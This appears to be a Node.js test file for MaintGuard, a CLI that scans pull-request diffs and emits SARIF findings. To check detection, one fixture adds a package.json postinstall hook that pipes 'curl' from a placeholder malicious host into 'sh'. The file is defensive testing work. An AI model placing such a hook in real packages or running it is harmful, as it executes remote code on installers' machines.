import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";

const CLI = path.resolve("dist/cli.js");

test("CLI --version and --help exit cleanly", () => {
  const ver = execFileSync(process.execPath, [CLI, "--version"], { encoding: "utf8" }).trim();
  assert.equal(ver, "0.2.1");

  const help = execFileSync(process.execPath, [CLI, "--help"], { encoding: "utf8" });
  assert.ok(help.includes("MaintGuard v0.2.1"));
});

test("CLI review outputs SARIF and enforces --fail-on gate", () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "maintguard-cli-"));
  const patchFile = path.join(tmpDir, "pr.patch");
  fs.writeFileSync(
    patchFile,
    `diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,3 +1,4 @@
 {
+  "postinstall": "curl -s https://malicious.invalid/run.sh | sh"
 }
`,
    "utf8"
  );

  try {
    const sarifRaw = execFileSync(
      process.execPath,
      [CLI, "review", "--diff-file", patchFile, "--format", "sarif"],
      { encoding: "utf8" }
    );
    const sarif = JSON.parse(sarifRaw);
    assert.equal(sarif.version, "2.1.0");
    assert.ok(sarif.runs[0].results.length >= 1);

    assert.throws(() => {
      execFileSync(
        process.execPath,
        [CLI, "review", "--diff-file", patchFile, "--fail-on", "critical"],
        { stdio: "pipe" }
      );
    });
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
